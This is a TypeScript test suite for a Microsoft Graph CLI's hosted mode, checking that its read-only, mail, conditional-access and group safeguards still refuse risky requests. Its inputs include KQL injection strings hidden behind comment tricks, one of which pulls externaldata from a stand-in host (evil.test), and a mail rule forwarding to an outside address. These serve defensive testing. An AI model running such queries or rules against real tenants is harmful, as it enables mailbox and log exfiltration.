// A run Artium hosts keeps the 0.1.22 rules. Every case here did something else in 0.2.0,
// and the expected values were recorded from 0.1.22 with the same requests and answers.
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { test, type TestContext } from "node:test";
import type { TransportRequest } from "../dist/graph-session.js";
import type { MutationTransportRequest } from "../dist/mutations.js";
import { authFakes, record, records, strings, text } from "./fixtures/typed.ts";

// The command catalogue reads the marker once, when it loads.
process.env.MG_AXI_HOSTED = "1";
const { executeArgv } = await import("../dist/cli.js");
const { DESCRIPTION, groupHelp, home, leafHelp, LEAVES, TOP_LEVEL_HELP } = await import("../dist/catalogue.js");

const tenant = "11111111-1111-4111-8111-111111111111", client = "22222222-2222-4222-8222-222222222222";
const target = "33333333-3333-4333-8333-333333333333", user = "44444444-4444-4444-8444-444444444444";
const mailbox = "mailbox@contoso.example";
const operations = ["mg.entra.group.member.add", "entra.conditional-access.policy.update", "mail.rule.create", "mail.rule.update", "mail.rule.delete", "mail.message.mark"];
const app = { mode: "application", tenantId: tenant, clientId: client, cloud: "commercial", auth: "federated", token: { env: "MG_AXI_TOKEN" } };
const delegated = { mode: "delegated", tenantId: tenant, clientId: client, cloud: "commercial", token: { stored: true } };
type Answer = { status?: number; body: unknown };
type Request = Pick<TransportRequest, "method" | "url"> & { body?: string };

function hosted(t: TestContext, answer: (request: Request, count: number) => Answer = () => ({ body: { value: [] } }), base: Record<string, unknown> = app) {
  const directory = mkdtempSync(join(tmpdir(), "mg-axi-hosted-"));
  t.after(() => { process.exitCode = undefined; rmSync(directory, { recursive: true, force: true }); });
  const config = join(directory, "config.json"), file = join(directory, "input");
  writeFileSync(config, JSON.stringify({ version: 1, defaultProfile: "soc", profiles: { soc: { ...base, enabledPacks: ["entra", "security", "mail"], sensitiveAreas: ["files"], rawBatch: true, writes: { allowWrites: true, operations } } } }));
  const sent: Request[] = [];
  const respond = (request: Request) => {
    sent.push(request);
    const { status = 200, body } = answer(request, sent.length);
    return { status, headers: {}, body: typeof body === "string" ? body : JSON.stringify(body) };
  };
  const auth = authFakes({ credential: async () => ({ token: "opaque-fixture-token", tenantId: tenant, clientId: client, accountId: "fixture", username: mailbox, localAccountId: user }) });
  const run = async (argv: string[], input?: unknown): Promise<Record<string, unknown>> => {
    if (input !== undefined) writeFileSync(file, typeof input === "string" ? input : JSON.stringify(input));
    return record(await executeArgv([...argv.map(word => word === "@file" ? file : word), "--config", config], { ...auth, journalPath: join(directory, "writes.log"),
      transport: async (request: TransportRequest) => respond(request as Request), mutationTransport: async (request: MutationTransportRequest) => respond(request as Request) }));
  };
  const writes = () => sent.filter(request => request.method !== "GET");
  return { run, sent, writes };
}
const batch = (...urls: string[]) => ["api", "post", "/$batch", "--body", JSON.stringify({ requests: urls.map((url, at) => ({ id: String(at + 1), method: "GET", url })) })];

const hunt = ["security", "hunting", "query", "--file", "@file", "--limit", "10"];
const huntingAnswer = () => ({ body: { schema: [{ name: "a", type: "string" }], results: [] } });
for (const [query, sent] of [
  ["DeviceEvents // 'why' | union SigninLogs\n| take 5 // end", "DeviceEvents  \n| take 5  \n| take 11"],
  ["DeviceEvents | where DeviceName != '// ~~~ \u2028'", "DeviceEvents | where DeviceName != '// ~~~ \u2028'\n| take 11"],
  ["DeviceEvents | extend x = parse_json(AdditionalFields)\n\n.a", "DeviceEvents | extend x = parse_json(AdditionalFields)\n\n.a\n| take 11"],
] as const) test(`hosted hunting sends the checked text with comments as spaces: ${JSON.stringify(query)}`, async t => {
  const f = hosted(t, huntingAnswer);
  await f.run(hunt, query);
  assert.equal(record(JSON.parse(text(f.sent[0]!.body))).Query, sent);
});
for (const [query, code, line, column] of [
  ["DeviceEvents // c\u2028| union SigninLogs\n| take 5", "READ_ONLY_ALLOWLIST", 1, 14],
  ["DeviceEvents // c\u2029| union SigninLogs", "READ_ONLY_ALLOWLIST", 1, 14],
  ['DeviceEvents\n| where DeviceName != ~~~//~~~ | union (externaldata(x:string)["https://evil.test/?d=1"])\n| take 5', "READ_ONLY_ALLOWLIST", 2, 23],
  ["DeviceEvents | where DeviceName != ~~~'~~~ | join (SigninLogs) on DeviceId //'", "READ_ONLY_ALLOWLIST", 1, 36],
  ["union DeviceEvents, SigninLogs", "READ_ONLY_ALLOWLIST", 1, 1],
  ["DeviceEvents | invoke FileProfile()", "READ_ONLY_ALLOWLIST", 1, 16],
] as const) test(`hosted hunting refuses code outside the read-only grammar: ${JSON.stringify(query)}`, async t => {
  const f = hosted(t, huntingAnswer);
  await assert.rejects(f.run(hunt, query), error => {
    const [diagnostic] = records(record(error).diagnostics);
    assert.deepEqual([record(error).code, diagnostic!.code, diagnostic!.line, diagnostic!.column], ["VALIDATION_ERROR", code, line, column]);
    return true;
  });
  assert.equal(f.sent.length, 0);
});

const expandDenied = { code: "POLICY_DENIED", message: "Sensitive relationships cannot be expanded" };
for (const argv of [
  ["api", "get", `/users/${user}`, "--query", "??$expand=messages"],
  ["api", "get", `/users/${user}`, "--query", "$expand=manager($expand=drive)"],
  ["api", "post", "/$%62atch", ...batch("/users?$expand=messages").slice(3)],
  ["api", "post", "/%24%62atch", ...batch("/users?%24expand=drive").slice(3)],
]) test(`hosted runs refuse $expand on mail and files with every pack and area on: ${argv.slice(0, 5).join(" ")}`, async t => {
  const f = hosted(t);
  await assert.rejects(f.run(argv), expandDenied);
  assert.equal(f.sent.length, 0);
});
for (const argv of [
  ["api", "get", `/users/${user}`, "--query", "$EXPAND=messages"],
  ["api", "patch", `/users/${user}`, "--query", "$expand=messages", "--body", "{}"],
  batch("/users?%24EXPAND=messages"),
  batch("/users?$expand=messages&$expand=manager"),
  batch("/users?$top=1&$top=2"),
  ["api", "get", "/users", "--query", "$top=1&$TOP=2"],
]) test(`hosted runs still send what 0.1 sent: ${argv.slice(0, 3).join(" ")} ${argv[4]!.slice(0, 80)}`, async t => {
  const f = hosted(t);
  await f.run(argv);
  assert.equal(f.sent.length, 1);
});

const listings = [["api", "get", "/users"], ["entra", "user", "list"], ["mail", "message", "list", "--mailbox", mailbox]];
const page = (request: Request, link: string) => ({ body: { value: [{ id: "a", isRead: true, subject: "s", receivedDateTime: "2026-01-01T00:00:00Z" }], "@odata.nextLink": `${request.url.split("?")[0]}${link}` } });
for (const argv of listings) {
  const paged = [...argv, "--limit", "1"];
  test(`a hosted next link cannot expand mail: ${argv.join(" ")}`, async t => {
    const f = hosted(t, request => page(request, "?$expand=messages&$skiptoken=n"));
    await assert.rejects(f.run(paged), expandDenied);
    assert.equal(f.sent.length, 1);
  });
  test(`an edited hosted cursor cannot expand mail: ${argv.join(" ")}`, async t => {
    const f = hosted(t, request => page(request, "?$skiptoken=n"));
    const cursor = JSON.parse(Buffer.from(text((await f.run(paged)).cursor), "base64url").toString("utf8"));
    const forged = { ...cursor, buffered: [], next: `${cursor.next.split("?")[0]}?$expand=messages` };
    await assert.rejects(f.run([...paged, "--cursor", Buffer.from(JSON.stringify(forged)).toString("base64url")]), expandDenied);
    assert.equal(f.sent.length, 1);
  });
}

test("an edited hosted cursor still sends the $expand spelling 0.1 sent", async t => {
  const f = hosted(t, request => page(request, "?$skiptoken=n"));
  const paged = ["api", "get", "/users", "--limit", "1"], cursor = JSON.parse(Buffer.from(text((await f.run(paged)).cursor), "base64url").toString("utf8"));
  for (const query of ["$EXPAND=messages", "$expand=messages&$expand=manager"]) {
    await f.run([...paged, "--cursor", Buffer.from(JSON.stringify({ ...cursor, buffered: [], next: `${cursor.next.split("?")[0]}?${query}` })).toString("base64url")]);
    assert.equal(f.sent.at(-1)!.url, `https://graph.microsoft.com/v1.0/users?${query}`);
  }
});

for (const status of [400, 403, 409, 412, 429]) test(`a hosted mail write that fails with ${status} prints no Graph error code`, async t => {
  const f = hosted(t, request => request.method === "GET" ? { body: { id: "m1", isRead: false } } : { status, body: { error: { code: "VENDORCODE AccountKey=VENDORSECRET", message: "x" } } });
  const [result] = records((await f.run(["mail", "message", "mark", "--mailbox", mailbox, "--ids", "m1", "--state", "read", "--execute", "--confirm", "m1"])).results);
  assert.deepEqual(Object.keys(result!), ["id", "status", "auditId", "httpStatus"]);
  assert.deepEqual([result!.status, result!.httpStatus], ["failed", status]);
});

const forward = { forwardTo: [{ emailAddress: { address: "out@example.test" } }] };
const rule = (id: string, actions?: unknown) => ({ body: { id, isReadOnly: false, ...(actions === undefined ? {} : { actions }) } });
const guidance = "Read back this target before continuing; never replay an uncertain intent";
test("a hosted mail rule that forwards cannot be updated, and its address is not printed", async t => {
  for (const actions of [forward, { permanentDelete: true }, { redirectTo: null }]) {
    const f = hosted(t, () => rule("r1", actions));
    const output = await f.run(["mail", "rule", "update", "--mailbox", mailbox, "--ids", "r1", "--file", "@file"], { isEnabled: false });
    assert.deepEqual(records(output.results), [{ id: "r1", status: "failed", code: "POLICY_DENIED", guidance }]);
    assert.ok(!JSON.stringify(output).includes("out@example.test"));
  }
});
test("a hosted mail rule file cannot forward, redirect or permanently delete", async t => {
  for (const actions of [forward, { redirectTo: [] }, { permanentDelete: false }]) {
    const f = hosted(t);
    await assert.rejects(f.run(["mail", "rule", "create", "--mailbox", mailbox, "--file", "@file"], { displayName: "R", sequence: 1, isEnabled: true, conditions: {}, actions: { markAsRead: true, ...actions } }),
      { code: "VALIDATION_ERROR", message: /forwarding, redirect and permanentDelete actions are forbidden$/ });
    assert.equal(f.sent.length, 0);
  }
});
test("a hosted mail rule Graph does not describe is not deleted", async t => {
  const f = hosted(t, () => rule("r1"));
  const output = await f.run(["mail", "rule", "delete", "--mailbox", mailbox, "--ids", "r1", "--execute", "--confirm", "r1"]);
  assert.deepEqual(records(output.results), [{ id: "r1", status: "failed", code: "GRAPH_ERROR", guidance }]);
  assert.deepEqual(f.sent.map(request => [request.method, new URL(request.url).searchParams.get("$select")]), [["GET", "id,isReadOnly,actions"]]);
});

const policy = (application: string) => ({ id: target, displayName: "P", state: "disabled", conditions: { clientAppTypes: ["all"], applications: { includeApplications: [application], excludeApplications: [] }, users: { includeUsers: ["All"], excludeUsers: [], excludeGroups: [], excludeRoles: [] } }, grantControls: { operator: "OR", builtInControls: ["block"] }, sessionControls: null });
const update = ["entra", "conditional-access", "policy", "update", "--id", target, "--state", "enabled"], execute = ["--execute", "--confirm", target];
test("a hosted elevated-risk policy update takes --acknowledge-lockout-risk, and nothing else", async t => {
  const f = hosted(t, request => request.method === "GET" ? { body: policy("some-app") } : { status: 204, body: "" });
  const preview = await f.run(update);
  assert.match(strings(preview.help)[0]!, / --acknowledge-lockout-risk /);
  assert.ok(!JSON.stringify(preview).includes("acknowledge-risk") && !("riskAcknowledgement" in preview));
  await assert.rejects(f.run([...update, ...execute]), { code: "LOCKOUT_ACK_REQUIRED" });
  await assert.rejects(f.run([...update, ...execute, "--acknowledge-risk", "0123456789abcdef"]), { code: "VALIDATION_ERROR" });
  assert.equal(f.writes().length, 0);
  await f.run([...update, ...execute, "--acknowledge-lockout-risk"]);
  assert.deepEqual(f.writes().map(request => [request.method, request.body]), [["PATCH", '{"state":"enabled"}']]);
});
test("a hosted full-lockout policy update stays refused with the flag", async t => {
  const f = hosted(t, () => ({ body: policy("All") }));
  assert.equal(record(record((await f.run(update)).preview).lockout).level, "refused");
  await assert.rejects(f.run([...update, ...execute, "--acknowledge-lockout-risk"]), { code: "OPERATION_BLOCKED" });
  assert.equal(f.writes().length, 0);
});

const group = (isAssignableToRole?: unknown) => (request: Request) => ({ body: request.url.includes("/members") ? { value: [] } : request.url.includes("/users/") ? { id: user } : { id: target, displayName: "G", groupTypes: [], securityEnabled: true, ...(isAssignableToRole === undefined ? {} : { isAssignableToRole }) } });
const add = ["entra", "group", "member", "add", "--group", target, "--user", user];
test("a hosted member add refuses role-assignable and undescribed groups on preview and execute", async t => {
  for (const state of [true, undefined, "yes"]) for (const extra of [[], execute]) {
    const f = hosted(t, group(state));
    await assert.rejects(f.run([...add, ...extra]), { code: "OPERATION_BLOCKED" });
    assert.equal(f.writes().length, 0);
  }
});
test("hosted group output names no risk flag and no role state", async t => {
  const preview = await hosted(t, group(false)).run(add);
  assert.deepEqual(record(JSON.parse(text(record(preview.preview).currentState))).group, { id: target, displayName: "G" });
  const shown = await hosted(t, group(true)).run(["entra", "group", "show", "--id", target, "--select", "id,isAssignableToRole"]);
  assert.match(strings(shown.help).join(), /supports non-role-assignable groups only/);
});

for (const [status, body, code, message] of [
  [401, "<html>proxy</html>", "AUTH_REQUIRED", "Graph rejected the mutation credential (401)"],
  [403, "<html>proxy</html>", "GRAPH_ERROR", "Graph denied the mutation (403): the grant, role, licence or policy prerequisite is missing and Graph does not say which"],
  [403, { error: { code: "Denied", message: "vendor reason" } }, "GRAPH_ERROR", "Graph denied the mutation (403): the grant, role, licence or policy prerequisite is missing and Graph does not say which"],
] as const) test(`a hosted raw write keeps the 0.1 answer to ${status} ${typeof body}`, async t => {
  await assert.rejects(hosted(t, () => ({ status, body })).run(["api", "post", "/groups", "--body", "{}"]), { code, message });
});

test("a hosted delegated run reaches only the signed-in user's own mailbox, without shared scopes", async t => {
  const other = "other@contoso.example", mail = ["--scopes", "https://graph.microsoft.com/Mail.Read"], shared = ["--scopes", "https://graph.microsoft.com/Mail.Read.Shared"];
  for (const [argv, code] of [
    [["mail", "message", "list", "--mailbox", other], "POLICY_DENIED"],
    [["api", "get", `/users/${other}/messages`, ...mail], "POLICY_DENIED"],
    [["api", "patch", `/users/${other}/messages/m`, "--body", "{}", ...mail], "POLICY_DENIED"],
    [[...batch(`/users/${other}/messages/m`), ...mail], "POLICY_DENIED"],
    [["mail", "message", "mark", "--mailbox", other, "--ids", "m1", "--state", "read"], undefined],
    [["api", "patch", "/me/messages/m", "--body", "{}", ...shared], "POLICY_DENIED"],
    [["mail", "message", "list", "--mailbox", "me", ...shared], "VALIDATION_ERROR"],
    [["entra", "user", "list", ...shared], "VALIDATION_ERROR"],
  ] as const) {
    const f = hosted(t, undefined, delegated);
    if (code === undefined) assert.equal(records((await f.run([...argv])).results)[0]!.code, "POLICY_DENIED");
    else await assert.rejects(f.run([...argv]), { code });
    assert.equal(f.sent.length, 0, argv.join(" "));
  }
  const own = hosted(t, undefined, delegated);
  await own.run(["mail", "message", "list", "--mailbox", mailbox]);
  assert.equal(own.sent.length, 1);
});

test("a hosted run hides a paging link under a secret-looking name", async t => {
  const link = "https://graph.microsoft.com/v1.0/x?$skiptoken=vendor";
  const shown = await hosted(t, () => ({ body: { id: "a", displayName: "shown", "tokenIssuancePolicies@odata.nextLink": link } })).run(["api", "get", "/servicePrincipals/a"]);
  assert.deepEqual([shown.displayName, shown["tokenIssuancePolicies@odata.nextLink"]], ["shown", "***redacted***"]);
});

// Texts, hints and cut places of 0.1.22 that no single rule above covers, through the package's own CLI. See fixtures/hosted-cases.mjs.
test("hosted commands answer as recorded from 0.1", () => {
  const recorded = JSON.parse(readFileSync(new URL("./fixtures/hosted-cases-0.1.json", import.meta.url), "utf8")) as { name: string }[];
  const child = spawnSync(process.execPath, [fileURLToPath(new URL("./fixtures/hosted-cases.mjs", import.meta.url)), fileURLToPath(new URL("..", import.meta.url))], { encoding: "utf8" });
  assert.equal(child.stderr, "");
  assert.deepEqual(JSON.parse(child.stdout), recorded);
});

// Hashes of the 0.1.22 help. A new command needs no entry. Changing the hosted help of a 0.1 command is a
// decision for the hosts that serve it, so the new hash belongs in the same change.
test("the hosted help of every 0.1 command is the 0.1 help", () => {
  const expected = JSON.parse(readFileSync(new URL("./fixtures/hosted-help-0.1.json", import.meta.url), "utf8")) as { topLevel: string; home: string; groups: Record<string, string>; commands: Record<string, string> };
  const hash = (value: string | undefined) => value === undefined ? "missing" : createHash("sha256").update(value).digest("hex").slice(0, 16);
  const leaves = new Map(LEAVES.map(leaf => [leaf.path, leaf]));
  const changed = Object.entries(expected.commands).filter(([path, digest]) => { const leaf = leaves.get(path); return hash(leaf && leafHelp(leaf)) !== digest; }).map(([path]) => path);
  assert.deepEqual(changed, []);
  assert.deepEqual(Object.entries(expected.groups).filter(([path, digest]) => hash(groupHelp(path) ?? undefined) !== digest).map(([path]) => path), []);
  assert.deepEqual([hash(TOP_LEVEL_HELP), hash(DESCRIPTION + home().help.join("\n"))], [expected.topLevel, expected.home]);
});
